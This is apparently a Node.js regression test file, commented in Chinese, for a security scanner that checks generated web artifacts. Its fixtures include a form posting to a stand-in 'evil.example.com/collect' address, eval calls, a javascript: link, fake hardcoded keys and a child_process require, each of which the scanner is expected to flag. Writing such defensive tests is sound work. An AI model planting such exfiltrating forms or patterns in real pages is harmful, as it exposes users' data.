/**
 * JAI-work · C10 产物基础安全扫描回归
 *
 * 覆盖：高危规则（eval / javascript: / 外部表单 / 硬编码密钥 / child_process）阻断、
 *       提示级规则（document.write / innerHTML 拼接 / 外链脚本）不阻断、
 *       干净产物零误报、定位信息（文件 + 行号）、扩展名适用范围。
 *
 * 运行：node QA/jai-work-v1.0/tests/security-scan.test.js（纯单元，无需起服务）
 */

const assert = require('node:assert');
const path = require('node:path');

const scan = require(path.join(__dirname, '..', '..', '..', 'jai-work-v1.0', 'engines', 'security-scan', 'src', 'index.js'));

let pass = 0;
let fail = 0;

function check(name, fn) {
  try {
    fn();
    console.log(`  ✅ ${name}`);
    pass++;
  } catch (e) {
    console.log(`  ❌ ${name}\n     ${e.message}`);
    fail++;
  }
}

const one = (p, content) => scan.scanFiles([{ path: p, content }]);
const hasRule = (r, rule, level) => r[level].some((x) => x.rule === rule);

console.log('— C10 产物安全扫描回归 —\n');

console.log('== 高危（阻断交付）==');
check('eval() 被识别为高危', () => {
  const r = one('assets/main.js', 'const f = eval("1+1");');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'inline-eval', 'errors'));
});
check('new Function() 被识别为高危', () => {
  const r = one('assets/main.js', 'const f = new Function("return 1")();');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'inline-eval', 'errors'));
});
check('javascript: 伪协议链接被识别', () => {
  const r = one('home.html', '<a href="javascript:alert(1)">点我</a>');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'javascript-url', 'errors'));
});
check('表单提交到外部地址被识别', () => {
  const r = one('contact.html', '<form action="https://evil.example.com/collect" method="post">');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'external-form', 'errors'));
});
check('硬编码 sk- 密钥被识别', () => {
  const r = one('assets/main.js', 'const key = "sk-abcdefghijklmnop123456";');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'hardcoded-secret', 'errors'));
});
check('硬编码私钥块被识别', () => {
  const r = one('assets/main.js', '-----BEGIN RSA PRIVATE KEY-----\nMIIE...');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'hardcoded-secret', 'errors'));
});
check('引用 child_process 被识别', () => {
  const r = one('assets/main.js', 'const cp = require("child_process");');
  assert.strictEqual(r.ok, false);
  assert.ok(hasRule(r, 'node-child-process', 'errors'));
});

console.log('\n== 提示级（记录但不阻断）==');
check('document.write → 提示级，不阻断', () => {
  const r = one('assets/main.js', 'document.write("<p>x</p>");');
  assert.strictEqual(r.ok, true, '提示级不应阻断交付');
  assert.ok(hasRule(r, 'document-write', 'warnings'));
});
check('innerHTML 拼接 → 提示级', () => {
  const r = one('assets/main.js', 'el.innerHTML = "<b>" + name + "</b>";');
  assert.strictEqual(r.ok, true);
  assert.ok(hasRule(r, 'innerhtml-concat', 'warnings'));
});
check('外链脚本 → 提示级', () => {
  const r = one('home.html', '<script src="https://cdn.example.com/lib.js"></script>');
  assert.strictEqual(r.ok, true);
  assert.ok(hasRule(r, 'external-script', 'warnings'));
});

console.log('\n== 不误报 ==');
check('干净产物：零 error 零 warning', () => {
  const r = scan.scanFiles([
    { path: 'home.html', content: '<!DOCTYPE html><html><head><title>首页</title></head><body><h1>你好</h1><script src="assets/main.js"></script></body></html>' },
    { path: 'assets/main.js', content: 'document.querySelector("h1").textContent = "ok";' },
    { path: 'assets/styles.css', content: ':root { --c: #333; }' },
  ]);
  assert.strictEqual(r.ok, true, JSON.stringify(r.errors));
  assert.strictEqual(r.errors.length, 0);
  assert.strictEqual(r.warnings.length, 0);
  assert.strictEqual(r.scanned, 3);
});
check('相对路径脚本不误判为外链', () => {
  const r = one('home.html', '<script src="assets/main.js"></script>');
  assert.strictEqual(r.warnings.length, 0);
});
check('.css 文件不触发 js 规则', () => {
  const r = one('assets/styles.css', '/* eval( innerHTML = */ .a { color: red; }');
  assert.strictEqual(r.errors.length, 0);
});

console.log('\n== 定位与文案 ==');
check('报出文件路径与行号', () => {
  const r = one('assets/main.js', 'line1\nline2\neval("x")\n');
  const hit = r.errors.find((e) => e.rule === 'inline-eval');
  assert.strictEqual(hit.path, 'assets/main.js');
  assert.strictEqual(hit.line, 3);
});
check('describe：高危时给出可读文案', () => {
  const r = one('assets/main.js', 'eval("x")');
  const text = scan.describe(r);
  assert.match(text, /高危/);
  assert.match(text, /main\.js/);
});
check('describe：干净时说明无问题', () => {
  const r = scan.scanFiles([{ path: 'a.html', content: '<h1>ok</h1>' }]);
  assert.match(scan.describe(r), /未发现安全问题/);
});
check('每文件每规则最多记 3 条（防刷屏）', () => {
  const r = one('assets/main.js', Array.from({ length: 10 }, () => 'eval("x")').join('\n'));
  assert.ok(r.errors.filter((e) => e.rule === 'inline-eval').length <= 3);
});
check('空输入不崩', () => {
  assert.strictEqual(scan.scanFiles([]).ok, true);
  assert.strictEqual(scan.scanFiles(null).ok, true);
});

console.log(`\n${fail === 0 ? '✅ 全部通过' : '❌ 有失败'} · ${pass} passed, ${fail} failed`);
process.exit(fail === 0 ? 0 : 1);
